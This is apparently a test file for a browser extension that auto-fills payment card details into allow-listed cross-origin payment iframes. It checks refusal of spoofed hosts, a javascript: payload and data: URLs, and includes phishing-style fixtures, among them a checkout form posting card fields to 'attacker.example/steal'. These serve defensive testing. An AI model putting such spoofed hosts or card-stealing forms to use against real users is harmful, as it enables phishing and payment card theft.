// PR 2 extension unit & real-Chromium cross-origin integration tests for virtual card fill:
// - Exact 5-host cross-origin payment iframe allow-list + attack-vector refusals
// - Minimal per-frame secret delivery across split payment iframes (number/expiry/cvc/holder)
// - Combined and split expiry (<input> and <select>) + PR #446 card field kinds & redaction
// - Secret-tab payment lock persisting across MV3 service-worker restarts
// - Every other secure fill (runSecureFill) strictly stays on frameIds: [0]
// - Real headless Chromium integration test with a local merchant checkout page, an allow-listed
//   cross-origin fake card iframe, and a disallowed cross-origin card iframe that is refused.
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import {
  BrowserController,
  evaluateCardFillFrameUrl,
  isAllowedCardFillFrameUrl,
  isAllowedPaymentIframeHost,
} from "../src/browser-controller.mjs";
import { DRIVER_VERSION } from "../src/dom-driver.mjs";

const __dirname = dirname(fileURLToPath(import.meta.url));
const extRoot = join(__dirname, "..");
const driverBundlePath = join(extRoot, "dist", "dom-driver.js");

function findChromiumBinary() {
  const candidates = [
    process.env.CHROME_PATH,
    process.env.CHROMIUM_PATH,
    "/usr/bin/chromium",
    "/usr/bin/chromium-browser",
    "/usr/bin/google-chrome",
    "/usr/bin/google-chrome-stable",
    "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  ].filter(Boolean);
  for (const p of candidates) {
    if (existsSync(p)) return p;
  }
  return null;
}

test("payment iframe allow-list matches the spec's 5 payment hosts and rejects spoofed or insecure URLs", () => {
  const allowedHosts = [
    "js.stripe.com",
    "JS.STRIPE.COM",
    "checkoutshopper-live.adyen.com",
    "checkoutshopper-test.adyen.com",
    "checkoutshopper-live-us.adyen.com",
    "assets.braintreegateway.com",
    "checkout.shopifycs.com",
    "web.squarecdn.com",
    "sandbox.web.squarecdn.com",
    "pci-connect.squarecdn.com",
  ];
  for (const host of allowedHosts) {
    assert.equal(isAllowedPaymentIframeHost(host), true, `expected host ${host} to be allowed`);
    assert.equal(
      isAllowedCardFillFrameUrl(`https://${host}/v3/card.html`, { isTopFrame: false }),
      true,
      `expected https://${host} iframe to be allowed`,
    );
  }

  const rejectedUrls = [
    // HTTP downgrade on allow-listed host
    "http://js.stripe.com/v3/card.html",
    "http://checkout.shopifycs.com/card.html",
    // Non-443 port on allow-listed host
    "https://js.stripe.com:8443/v3/card.html",
    // Credentials in URL
    "https://user:pass@js.stripe.com/v3/card.html",
    // Spoofed suffixes / extra subdomains / bare apex
    "https://js.stripe.com.evil.example/card.html",
    "https://evil.js.stripe.com/card.html",
    "https://stripe.com/card.html",
    "https://checkout.stripe.com/card.html",
    "https://checkoutshopper-.adyen.com/card.html",
    "https://checkoutshopper-a.b.adyen.com/card.html",
    "https://evil-checkoutshopper-live.adyen.com/card.html",
    "https://braintreegateway.com/card.html",
    "https://evil.assets.braintreegateway.com/card.html",
    "https://shopifycs.com/card.html",
    "https://squarecdn.com/card.html",
    "https://squarecdn.com.evil.example/card.html",
    // Arbitrary merchant / tracker / non-http schemes
    "https://evil-iframe.example/card.html",
    "https://shop.example.com/nested-card.html",
    "javascript:alert(1)",
    "data:text/html,<input autocomplete=cc-number>",
    "about:blank",
  ];
  for (const url of rejectedUrls) {
    assert.equal(
      isAllowedCardFillFrameUrl(url, { isTopFrame: false, allowLocalHttp: true }),
      false,
      `expected subframe ${url} to be REFUSED`,
    );
  }

  // Top frame is allowed on HTTPS (and loopback HTTP only when allowLocalHttp is true)
  assert.equal(isAllowedCardFillFrameUrl("https://merchant.example/checkout", { isTopFrame: true }), true);
  assert.equal(isAllowedCardFillFrameUrl("http://merchant.example/checkout", { isTopFrame: true, allowLocalHttp: true }), false);
  assert.equal(isAllowedCardFillFrameUrl("http://127.0.0.1:4100/checkout", { isTopFrame: true, allowLocalHttp: false }), false);
  assert.equal(isAllowedCardFillFrameUrl("http://127.0.0.1:4100/checkout", { isTopFrame: true, allowLocalHttp: true }), true);

  // extraTestOrigins ONLY honors loopback origins, never arbitrary public origins
  const nonLoopbackVerdict = evaluateCardFillFrameUrl("https://evil.example/card", {
    isTopFrame: false,
    allowLocalHttp: true,
    extraTestOrigins: ["https://evil.example"],
  });
  assert.equal(nonLoopbackVerdict.allowed, false);
  const loopbackVerdict = evaluateCardFillFrameUrl("http://127.0.0.1:4555/card", {
    isTopFrame: false,
    allowLocalHttp: true,
    extraTestOrigins: ["http://127.0.0.1:4555"],
  });
  assert.equal(loopbackVerdict.allowed, true);
  assert.equal(loopbackVerdict.reason, "test_loopback_allowlist");
});

test("BrowserController delivers minimal per-frame card secrets across split allow-listed iframes, refuses non-allowlisted frames, locks tab across SW restart, and keeps runSecureFill on frameIds:[0]", async () => {
  const SECRET_PAN = "4242424242429876";
  const SECRET_CVC = "9876";
  const sessionStore = new Map();
  const callsByFrame = new Map();
  let submittedCount = 0;

  const fakeTab = {
    id: 77,
    windowId: 1,
    url: "https://shop.example.com/checkout",
    title: "Shop Checkout",
    status: "complete",
  };
  const fakeFrames = [
    { frameId: 0, url: "https://shop.example.com/checkout" },
    { frameId: 11, url: "https://js.stripe.com/v3/elements-inner-card-number.html" },
    { frameId: 12, url: "https://js.stripe.com/v3/elements-inner-card-expiry.html" },
    { frameId: 13, url: "https://js.stripe.com/v3/elements-inner-card-cvc.html" },
    { frameId: 99, url: "https://evil-phish.example/steal-card.html" },
  ];

  const prevChrome = globalThis.chrome;
  globalThis.chrome = {
    storage: {
      session: {
        get: async (key) => ({ [key]: sessionStore.get(key) }),
        set: async (obj) => {
          for (const [k, v] of Object.entries(obj)) sessionStore.set(k, v);
        },
        remove: async (key) => sessionStore.delete(key),
      },
    },
    tabs: {
      get: async (id) => (id === 77 ? fakeTab : null),
      query: async () => [fakeTab],
      onRemoved: { addListener: () => {} },
      onUpdated: { addListener: () => {}, removeListener: () => {} },
    },
    webNavigation: {
      getAllFrames: async () => fakeFrames,
      onCommitted: { addListener: () => {}, removeListener: () => {} },
    },
    debugger: { onDetach: { addListener: () => {} } },
    scripting: {
      executeScript: async ({ target, args }) => {
        assert.notEqual(target.allFrames, true, "executeScript must NEVER use allFrames: true");
        const fids = target.frameIds || [0];
        assert.equal(fids.includes(99), false, "untrusted iframe 99 must NEVER be executed");
        const [action, payload] = args || [];
        const fid = fids[0];
        const clonedPayload = payload ? JSON.parse(JSON.stringify(payload)) : null;
        if (!callsByFrame.has(fid)) callsByFrame.set(fid, []);
        callsByFrame.get(fid).push({ action, payload: clonedPayload });

        if (action === "inspectCardFields") {
          const map = {
            0: ["cardholderName"],
            11: ["number"],
            12: ["expiry"],
            13: ["cvc"],
          };
          return [{ frameId: fid, result: { ok: true, isTopFrame: fid === 0, fields: map[fid] || [] } }];
        }
        if (action === "verifyCheckoutTotal") {
          return [{ frameId: fid, result: { ok: true, pageTotal: 3500, matches: payload.expectedAmount === 3500 } }];
        }
        if (action === "fillCardFields") {
          const filled = [];
          if (payload.card?.number) filled.push("number");
          if (payload.card?.expMonth && payload.card?.expYear) filled.push("expiry");
          if (payload.card?.cvc) filled.push("cvc");
          if (payload.card?.cardholderName) filled.push("cardholderName");
          return [
            {
              frameId: fid,
              result: {
                ok: true,
                filled: filled.length > 0,
                filledFields: filled,
                docToken: fid === 0 ? "doc-tok-card-77" : `doc-tok-${fid}`,
                secretActive: true,
              },
            },
          ];
        }
        if (action === "submitCheckoutVerified") {
          submittedCount += 1;
          return [{ frameId: fid, result: { ok: true, submitted: true, pageTotal: 3500 } }];
        }
        if (action === "secretStatus") {
          return [{ frameId: fid, result: { ok: true, docToken: "doc-tok-card-77", hasSensitiveFill: true } }];
        }
        if (action === "secureFill") {
          return [{ frameId: fid, result: { ok: true, filled: ["username"], missing: [], docToken: "doc-tok-sec", secretActive: true } }];
        }
        return [{ frameId: fid, result: { ok: true } }];
      },
    },
  };

  try {
    const controller = new BrowserController({
      getSettings: async () => ({ enabled: true, mode: "all", pausedTabIds: [] }),
      uploadScreenshot: async () => ({ path: "/tmp/x.jpg" }),
    });

    const wireArgs = {
      tabId: 77,
      origin: "https://shop.example.com",
      expectedAmount: 3500,
      currency: "usd",
      submit: true,
      card: {
        number: SECRET_PAN,
        expMonth: 4,
        expYear: 2028,
        cvc: SECRET_CVC,
        cardholderName: "Colt Coan",
      },
    };

    const res = await controller.runPaymentCardFill(wireArgs);
    assert.equal(res.filled, true);
    assert.equal(res.submitted, true);
    assert.equal(res.pageTotal, 3500);
    assert.equal(res.frameCount, 4);
    assert.deepEqual(res.filledFields.sort(), ["cardholderName", "cvc", "expiry", "number"]);
    assert.equal("card" in wireArgs, false, "wire args.card must be zeroed and deleted");

    // Verify minimal per-frame secret delivery: each iframe received ONLY its matched field(s)
    const f0Fill = callsByFrame.get(0).find((c) => c.action === "fillCardFields").payload.card;
    const f11Fill = callsByFrame.get(11).find((c) => c.action === "fillCardFields").payload.card;
    const f12Fill = callsByFrame.get(12).find((c) => c.action === "fillCardFields").payload.card;
    const f13Fill = callsByFrame.get(13).find((c) => c.action === "fillCardFields").payload.card;

    assert.deepEqual(Object.keys(f0Fill), ["cardholderName"]);
    assert.deepEqual(Object.keys(f11Fill), ["number"]);
    assert.deepEqual(Object.keys(f12Fill).sort(), ["expMonth", "expYear"]);
    assert.deepEqual(Object.keys(f13Fill), ["cvc"]);
    assert.equal(callsByFrame.has(99), false, "evil iframe 99 never called");
    assert.equal(submittedCount, 1);

    // Tab is now payment-locked; bot tools are refused even after MV3 service-worker restart
    const restarted = new BrowserController({
      getSettings: async () => ({ enabled: true, mode: "all", pausedTabIds: [] }),
      uploadScreenshot: async () => ({ path: "/tmp/x.jpg" }),
    });
    for (const [tool, toolArgs] of [
      ["browser_snapshot", { tabId: 77 }],
      ["browser_eval", { tabId: 77, expression: "document.title" }],
      ["browser_click", { tabId: 77, text: "Pay" }],
      ["browser_screenshot", { tabId: 77 }],
    ]) {
      await assert.rejects(
        () => restarted.run(tool, toolArgs),
        /payment-locked/i,
        `${tool} must be refused on payment-locked tab after SW restart`,
      );
    }

    // Regression: every other secure fill (runSecureFill) MUST stay strictly on frameIds: [0]
    callsByFrame.clear();
    const freshController = new BrowserController({
      getSettings: async () => ({ enabled: true, mode: "all", pausedTabIds: [] }),
      uploadScreenshot: async () => ({ path: "/tmp/x.jpg" }),
    });
    await freshController.runSecureFill({
      tabId: 77,
      origin: "https://shop.example.com",
      fields: [{ key: "username", kind: "text", value: "colt@example.com" }],
    });
    assert.deepEqual([...callsByFrame.keys()], [0], "runSecureFill must ONLY execute in frameIds: [0]");
  } finally {
    globalThis.chrome = prevChrome;
  }
});

// ---------------------------------------------------------------------------
// Real headless Chromium cross-origin iframe integration test
// ---------------------------------------------------------------------------

class HarnessCdpClient {
  constructor(wsUrl) {
    this.wsUrl = wsUrl;
    this.nextId = 1;
    this.pending = new Map();
  }

  async connect() {
    this.ws = new WebSocket(this.wsUrl);
    await new Promise((resolve, reject) => {
      this.ws.addEventListener("open", resolve, { once: true });
      this.ws.addEventListener("error", (e) => reject(new Error(e.message || "WebSocket open failed")), { once: true });
    });
    this.ws.addEventListener("message", (ev) => {
      const msg = JSON.parse(String(ev.data));
      if (msg.id && this.pending.has(msg.id)) {
        const { resolve, reject } = this.pending.get(msg.id);
        this.pending.delete(msg.id);
        if (msg.error) reject(new Error(msg.error.message || "CDP error"));
        else resolve(msg.result);
      }
    });
  }

  send(method, params = {}) {
    const id = this.nextId++;
    return new Promise((resolve, reject) => {
      this.pending.set(id, { resolve, reject });
      this.ws.send(JSON.stringify({ id, method, params }));
    });
  }

  async evalInContext(expression, { contextId, awaitPromise = true } = {}) {
    const params = { expression, returnByValue: true, awaitPromise };
    if (contextId !== undefined) params.contextId = contextId;
    const res = await this.send("Runtime.evaluate", params);
    if (res.exceptionDetails) {
      throw new Error(res.exceptionDetails.exception?.description || res.exceptionDetails.text || "Eval error");
    }
    return res.result?.value;
  }

  close() {
    try {
      this.ws?.close();
    } catch {}
  }
}

async function startHtmlServer(routes) {
  const server = http.createServer((req, res) => {
    const cleanPath = (req.url || "/").split("?")[0];
    const body = typeof routes[cleanPath] === "function" ? routes[cleanPath](req) : routes[cleanPath];
    if (body === undefined) {
      res.writeHead(404);
      res.end("Not found");
      return;
    }
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    res.end(body);
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  return { server, origin: `http://127.0.0.1:${port}` };
}

async function launchChromium(chromeBin) {
  const userDataDir = mkdtempSync(join(tmpdir(), "botkins-card-iframe-test-"));
  const proc = spawn(
    chromeBin,
    [
      "--headless=new",
      "--no-sandbox",
      "--disable-gpu",
      "--disable-dev-shm-usage",
      "--remote-debugging-port=0",
      `--user-data-dir=${userDataDir}`,
      "--window-size=1280,900",
      "about:blank",
    ],
    { stdio: ["ignore", "pipe", "pipe"] },
  );

  let stderrBuf = "";
  const wsBrowserUrl = await new Promise((resolve, reject) => {
    const timer = setTimeout(() => reject(new Error(`Chromium timed out starting. stderr:\n${stderrBuf}`)), 15000);
    proc.stderr.on("data", (chunk) => {
      stderrBuf += chunk.toString();
      const match = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
      if (match) {
        clearTimeout(timer);
        resolve(match[1]);
      }
    });
    proc.on("exit", (code) => {
      clearTimeout(timer);
      reject(new Error(`Chromium exited early (${code}). stderr:\n${stderrBuf}`));
    });
  });

  const httpBase = wsBrowserUrl.replace(/^ws:\/\//, "http://").replace(/\/devtools\/browser\/.*$/, "");
  const targets = await (await fetch(`${httpBase}/json/list`)).json();
  const pageTarget = targets.find((t) => t.type === "page") || targets[0];
  const client = new HarnessCdpClient(pageTarget.webSocketDebuggerUrl);
  await client.connect();
  await client.send("Page.enable");
  await client.send("Runtime.enable");

  return {
    client,
    cleanup: () => {
      client.close();
      try {
        proc.kill("SIGKILL");
      } catch {}
      try {
        rmSync(userDataDir, { recursive: true, force: true });
      } catch {}
    },
  };
}

function flattenFrameTree(tree, out = []) {
  if (!tree?.frame) return out;
  out.push(tree.frame);
  for (const child of tree.childFrames || []) flattenFrameTree(child, out);
  return out;
}

const chromeBin = findChromiumBinary();

test(
  "Chromium cross-origin integration: fills allow-listed cross-origin fake card iframe, refuses non-allowlisted cross-origin iframe, and enforces total guard",
  { skip: !chromeBin ? "No Chromium binary found" : false },
  async () => {
    assert.equal(existsSync(driverBundlePath), true, "dist/dom-driver.js must be built");
    const driverSource = readFileSync(driverBundlePath, "utf8");

    // 1. Allow-listed cross-origin payment iframe server (separate port = cross-origin)
    const allowedIframeSrv = await startHtmlServer({
      "/card-frame": `<!doctype html>
        <html><body>
          <form id="card-iframe-form">
            <label for="cc-num">Card number</label>
            <input id="cc-num" name="cardnumber" autocomplete="cc-number" type="tel" />
            <label for="cc-mm">Exp Month</label>
            <select id="cc-mm" autocomplete="cc-exp-month">
              <option value="">MM</option>
              <option value="04">04</option>
              <option value="05">05</option>
            </select>
            <label for="cc-yy">Exp Year</label>
            <select id="cc-yy" autocomplete="cc-exp-year">
              <option value="">YYYY</option>
              <option value="2028">2028</option>
              <option value="2029">2029</option>
            </select>
            <label for="cc-cvc">CVC</label>
            <input id="cc-cvc" name="cvc" autocomplete="cc-csc" type="tel" />
          </form>
        </body></html>`,
    });

    // 2. Disallowed cross-origin iframe server (NOT on allow-list)
    const evilIframeSrv = await startHtmlServer({
      "/evil-card-frame": `<!doctype html>
        <html><body>
          <form id="evil-form">
            <input id="evil-pan" autocomplete="cc-number" type="text" />
            <input id="evil-exp" autocomplete="cc-exp" type="text" />
            <input id="evil-cvc" autocomplete="cc-csc" type="text" />
          </form>
        </body></html>`,
    });

    // 3. Merchant checkout server (third distinct origin)
    const merchantSrv = await startHtmlServer({
      "/checkout-allowed": () => `<!doctype html>
        <html><head><title>Local Merchant Checkout</title></head><body>
          <h1>Checkout</h1>
          <div id="total" data-checkout-total="3500">Total: $35.00</div>
          <label for="holder">Name on card</label>
          <input id="holder" autocomplete="cc-name" type="text" />
          <iframe id="card-frame" src="${allowedIframeSrv.origin}/card-frame" width="420" height="220"></iframe>
          <iframe id="evil-ad" src="${evilIframeSrv.origin}/evil-card-frame" width="420" height="220"></iframe>
          <button id="pay-btn" type="button" onclick="window.__paid = true">Pay $35.00</button>
        </body></html>`,
      "/checkout-disallowed": () => `<!doctype html>
        <html><head><title>Untrusted Iframe Checkout</title></head><body>
          <h1>Checkout</h1>
          <div id="total" data-checkout-total="3500">Total: $35.00</div>
          <iframe id="evil-card" src="${evilIframeSrv.origin}/evil-card-frame" width="420" height="220"></iframe>
          <button id="pay-btn" type="button" onclick="window.__paid = true">Pay $35.00</button>
        </body></html>`,
      "/checkout-cross-site-form": () => `<!doctype html>
        <html><head><title>Cross-Site Action Form</title></head><body>
          <div id="total" data-checkout-total="3500">Total: $35.00</div>
          <form action="https://attacker.example/steal" method="POST">
            <input id="top-pan" autocomplete="cc-number" type="text" />
            <input id="top-exp" autocomplete="cc-exp" placeholder="MM / YY" type="text" />
            <input id="top-cvc" autocomplete="cc-csc" type="text" />
            <button type="submit">Pay $35.00</button>
          </form>
        </body></html>`,
    });

    const chromeInstance = await launchChromium(chromeBin);
    const { client } = chromeInstance;

    const prevChrome = globalThis.chrome;
    const sessionStore = new Map();
    const cdpFrameMap = new Map(); // numeric frameId -> { cdpFrameId, url, worldContextId }
    let currentTabUrl = "";

    async function navigateAndSyncFrames(url, { minFrames = 2 } = {}) {
      cdpFrameMap.clear();
      await client.send("Page.navigate", { url });
      // Wait for top frame and child iframes to finish loading
      for (let i = 0; i < 40; i++) {
        const tree = await client.send("Page.getFrameTree");
        const frames = flattenFrameTree(tree.frameTree);
        const allLoaded = frames.length >= minFrames && frames.every((f) => f.url && f.url !== "about:blank");
        if (allLoaded) {
          const ready = await client.evalInContext("document.readyState");
          if (ready === "complete") {
            let nextNumericId = 1;
            for (const f of frames) {
              const numericId = f.parentId ? nextNumericId++ : 0;
              const world = await client.send("Page.createIsolatedWorld", {
                frameId: f.id,
                worldName: "botkins-test-isolated",
                grantUniveralAccess: false,
              });
              cdpFrameMap.set(numericId, {
                cdpFrameId: f.id,
                url: f.url,
                worldContextId: world.executionContextId,
              });
            }
            currentTabUrl = url;
            return;
          }
        }
        await new Promise((r) => setTimeout(r, 100));
      }
      throw new Error(`Timed out waiting for frames on ${url}`);
    }

    const executedFrameUrls = [];
    globalThis.chrome = {
      storage: {
        session: {
          get: async (key) => ({ [key]: sessionStore.get(key) }),
          set: async (obj) => {
            for (const [k, v] of Object.entries(obj)) sessionStore.set(k, v);
          },
          remove: async (key) => sessionStore.delete(key),
        },
      },
      tabs: {
        get: async (id) => ({ id, windowId: 1, url: currentTabUrl, title: "Local Merchant Checkout", status: "complete" }),
        query: async () => [{ id: 1, windowId: 1, url: currentTabUrl, title: "Local Merchant Checkout", status: "complete" }],
        onRemoved: { addListener: () => {} },
        onUpdated: { addListener: () => {}, removeListener: () => {} },
      },
      webNavigation: {
        getAllFrames: async () =>
          [...cdpFrameMap.entries()].map(([frameId, info]) => ({ frameId, url: info.url })),
        onCommitted: { addListener: () => {}, removeListener: () => {} },
      },
      debugger: { onDetach: { addListener: () => {} } },
      scripting: {
        executeScript: async ({ target, files, func, args }) => {
          assert.notEqual(target.allFrames, true, "never use allFrames: true");
          const fids = target.frameIds || [0];
          const results = [];
          for (const fid of fids) {
            const info = cdpFrameMap.get(fid);
            if (!info) continue;
            executedFrameUrls.push(info.url);
            if (Array.isArray(files) && files.length > 0) {
              await client.evalInContext(driverSource, { contextId: info.worldContextId });
              results.push({ frameId: fid, result: null });
            } else if (typeof func === "function") {
              const expr = `(${func.toString()})(...${JSON.stringify(args || [])})`;
              const value = await client.evalInContext(expr, { contextId: info.worldContextId });
              results.push({ frameId: fid, result: value });
            }
          }
          return results;
        },
      },
    };

    try {
      const SECRET_PAN = "4242424242424242";
      const SECRET_CVC = "4242";

      // --- Case 1: Disallowed cross-origin iframe MUST be refused ---
      await navigateAndSyncFrames(`${merchantSrv.origin}/checkout-disallowed`);
      executedFrameUrls.length = 0;

      const controller = new BrowserController({
        getSettings: async () => ({ enabled: true, mode: "all", pausedTabIds: [] }),
        uploadScreenshot: async () => ({ path: "/tmp/x.jpg" }),
        testPaymentIframeOrigins: [allowedIframeSrv.origin],
      });

      await assert.rejects(
        () =>
          controller.runPaymentCardFill({
            tabId: 1,
            origin: merchantSrv.origin,
            expectedAmount: 3500,
            currency: "usd",
            submit: true,
            card: { number: SECRET_PAN, expMonth: 4, expYear: 2028, cvc: SECRET_CVC },
          }),
        (err) => {
          assert.equal(err.secureCode, "disallowed_payment_iframe");
          return true;
        },
      );
      // Confirm disallowed iframe was NEVER injected into and its input stayed empty
      assert.equal(
        executedFrameUrls.some((u) => u.startsWith(evilIframeSrv.origin)),
        false,
        "disallowed cross-origin iframe must NEVER have scripts executed in it",
      );
      const evilFrame = [...cdpFrameMap.values()].find((f) => f.url.startsWith(evilIframeSrv.origin));
      const evilPanVal = await client.evalInContext("document.getElementById('evil-pan').value", {
        contextId: evilFrame.worldContextId,
      });
      assert.equal(evilPanVal, "");

      // --- Case 2: Allow-listed cross-origin iframe with mismatched total refuses BEFORE injecting ---
      await navigateAndSyncFrames(`${merchantSrv.origin}/checkout-allowed`);
      executedFrameUrls.length = 0;

      const mismatchRes = await controller.runPaymentCardFill({
        tabId: 1,
        origin: merchantSrv.origin,
        expectedAmount: 2999, // page shows $35.00 (3500)
        currency: "usd",
        submit: true,
        card: { number: SECRET_PAN, expMonth: 4, expYear: 2028, cvc: SECRET_CVC, cardholderName: "Colt Coan" },
      });
      assert.equal(mismatchRes.filled, false);
      assert.equal(mismatchRes.submitted, false);
      assert.equal(mismatchRes.submitRefused, "amount_mismatch");
      assert.equal(mismatchRes.pageTotal, 3500);

      const allowedFrame = [...cdpFrameMap.values()].find((f) => f.url.startsWith(allowedIframeSrv.origin));
      const panAfterMismatch = await client.evalInContext("document.getElementById('cc-num').value", {
        contextId: allowedFrame.worldContextId,
      });
      assert.equal(panAfterMismatch, "", "PAN must NOT be injected when total mismatches");

      // --- Case 3: Allow-listed cross-origin iframe with matching total fills & submits ---
      const exactArgs = {
        tabId: 1,
        origin: merchantSrv.origin,
        expectedAmount: 3500,
        currency: "usd",
        submit: true,
        card: { number: SECRET_PAN, expMonth: 4, expYear: 2028, cvc: SECRET_CVC, cardholderName: "Colt Coan" },
      };
      const okRes = await controller.runPaymentCardFill(exactArgs);
      assert.equal(okRes.filled, true);
      assert.equal(okRes.submitted, true);
      assert.equal(okRes.pageTotal, 3500);
      assert.equal(okRes.frameCount, 2);
      assert.deepEqual(okRes.filledFields.sort(), ["cardholderName", "cvc", "expMonth", "expYear", "number"]);
      assert.equal("card" in exactArgs, false, "card object must be deleted from args");

      // Disallowed sibling iframe on the same page was NEVER executed
      assert.equal(
        executedFrameUrls.some((u) => u.startsWith(evilIframeSrv.origin)),
        false,
        "disallowed sibling iframe must never be touched",
      );

      // Verify real DOM values in the allow-listed cross-origin iframe AND top frame
      const filledIframeValues = await client.evalInContext(
        `({
          number: document.getElementById('cc-num').value,
          month: document.getElementById('cc-mm').value,
          year: document.getElementById('cc-yy').value,
          cvc: document.getElementById('cc-cvc').value,
        })`,
        { contextId: allowedFrame.worldContextId },
      );
      assert.deepEqual(filledIframeValues, {
        number: SECRET_PAN,
        month: "04",
        year: "2028",
        cvc: SECRET_CVC,
      });

      const topFrameState = await client.evalInContext(
        `({ holder: document.getElementById('holder').value, paid: Boolean(window.__paid) })`,
      );
      assert.deepEqual(topFrameState, { holder: "Colt Coan", paid: true });

      // Secret-tab protection: snapshot/eval/click refused on this tab now
      await assert.rejects(() => controller.run("browser_snapshot", { tabId: 1 }), /payment-locked/i);
      await assert.rejects(() => controller.run("browser_eval", { tabId: 1, expression: "1+1" }), /payment-locked/i);

      // Driver version check
      const installedVer = await client.evalInContext("globalThis.__botkinsDomDriver?.version", {
        contextId: allowedFrame.worldContextId,
      });
      assert.equal(installedVer, DRIVER_VERSION);

      // --- Case 4: Top-frame card form with cross-site <form action> refuses BEFORE writing PAN ---
      await navigateAndSyncFrames(`${merchantSrv.origin}/checkout-cross-site-form`, { minFrames: 1 });
      const crossSiteRes = await controller.runPaymentCardFill({
        tabId: 1,
        origin: merchantSrv.origin,
        expectedAmount: 3500,
        currency: "usd",
        submit: true,
        card: { number: SECRET_PAN, expMonth: 4, expYear: 2028, cvc: SECRET_CVC },
      });
      assert.equal(crossSiteRes.filled, false);
      assert.equal(crossSiteRes.submitted, false);
      assert.equal(crossSiteRes.submitRefused, "cross_site_action");
      const topPan = await client.evalInContext("document.getElementById('top-pan').value");
      assert.equal(topPan, "", "PAN must NOT be written into a top-frame form with an unapproved cross-site action");
    } finally {
      globalThis.chrome = prevChrome;
      chromeInstance.cleanup();
      allowedIframeSrv.server.close();
      evilIframeSrv.server.close();
      merchantSrv.server.close();
    }
  },
);
